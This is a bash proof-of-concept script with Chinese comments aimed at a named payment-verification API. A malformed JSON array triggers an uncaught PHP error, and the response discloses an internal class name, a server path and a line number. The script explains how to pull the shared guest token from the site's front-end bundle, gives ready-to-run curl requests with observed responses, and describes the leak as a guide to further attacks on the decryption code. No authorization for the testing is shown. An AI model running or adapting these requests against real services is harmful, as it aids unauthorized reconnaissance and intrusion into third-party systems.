#!/usr/bin/env bash
# =============================================================================
# api.tokenstore.io POST /v1/verifications/basepay 数组入参 → 未捕获 TypeError 500
# 泄露内部类名 BMA\Base\Crypt 与源码绝对路径 /var/www/html/api/src/Rest/Verifications/Basepay.php:85
#
# 【原理】encryption 字段预期是三段式字符串（形如 "a.b.c"）；服务端未做入参类型
#        校验，直接把该字段传给 Crypt::decrypt()（string 类型声明）。
#        传 JSON 数组时 PHP 8 抛 TypeError 且未捕获，错误信封明文回显
#        内部类名 + 调用点文件绝对路径 + 行号。
#
# 【前置】
#   1) 访客 Bearer token：主站前端 bundle 内置硬编码，所有 /v1 接口通用
#      （拉主站 JS 包 grep "Bearer" 即得；此处脱敏为 $TOKEN）。
#   2) 任意未支付订单 orders_id（如 2415180）——仅为满足前置字段校验，
#      不是 500 的触发必要条件。
#
# 【判据】
#   - encryption 传数组   → HTTP 500，message 含
#     "BMA\\Base\\Crypt::decrypt(): Argument #1 ($encrypted_string) must be of
#      type string, array given, called in /var/www/html/api/src/Rest/Verifications/Basepay.php on line 85"
#     且 identifier=0（异常信封，非业务码）。
#   - encryption 传字符串 → HTTP 406 + identifier=3007（业务校验分支），
#     对照证明 500 是异常分支而非接口固有行为。
#
# 【失败常见原因】
#   - 401 / token 失效：访客 token 被轮换，重新从前端 bundle 提取。
#   - 回 406 "Invalid encryption token format"：说明 encryption 被当成了字符串，
#     JSON 数组没发出去（curl --data 里的 [] 被转义/吞掉）——检查 body 原文。
#   - 走了本地代理被改写/超时：加 --noproxy '*' 直连。
# =============================================================================

API="https://api.tokenstore.io/v1/verifications/basepay"
TOKEN="<REDACTED>"          # 前端 bundle 内置访客 token（grep Bearer 提取）
OID="2415180"               # 任意未支付订单号，仅用于过前置字段校验
HASH="0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
ADDR="0x0000000000000000000000000000000000000001"

# ① 触发：encryption 传 JSON 数组 → 500 泄露类名 + 绝对路径 + 行号
curl -sk --noproxy '*' -X POST "$API" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  --data "{\"orders_id\":\"$OID\",\"encryption\":[\"opwSTSiEGi60cMa3\",\"1\",\"x\"],\"hash\":\"$HASH\",\"sender_address\":\"$ADDR\"}"
# 实测回显（2026-11-09）：
# {"status":500,"message":"BMA\\Base\\Crypt::decrypt(): Argument #1 ($encrypted_string) must be of type string, array given, called in /var/www/html/api/src/Rest/Verifications/Basepay.php on line 85","translations":[],"identifier":0}

# ② 对照 A：encryption 传字符串（非三段格式）→ 406 业务校验分支
curl -sk --noproxy '*' -X POST "$API" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  --data "{\"orders_id\":\"$OID\",\"encryption\":\"opwSTSiEGi60cMa3\",\"hash\":\"$HASH\",\"sender_address\":\"$ADDR\"}"
# → {"status":406,"message":"Invalid encryption token format (expected 3 parts)","identifier":3007}

# ③ 对照 B：encryption 传三段字符串 → 406 订单校验分支
curl -sk --noproxy '*' -X POST "$API" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  --data "{\"orders_id\":\"$OID\",\"encryption\":\"1.opwSTSiEGi60cMa3.1\",\"hash\":\"$HASH\",\"sender_address\":\"$ADDR\"}"
# → {"status":406,"message":"Order ID verification failed.","identifier":3007}

# 【泄露面解读】500 信封直接给出：
#   - 后端语言/命名空间：PHP 8（string 类型声明触发 TypeError），自研 BMA\Base 加密库
#   - 目录结构：/var/www/html/api/src/Rest/Verifications/Basepay.php（Laravel 风格单体）
#   - 精确调用行号 85 → 后续审计时直接定位该文件 decrypt() 调用链（加密面/反序列化面）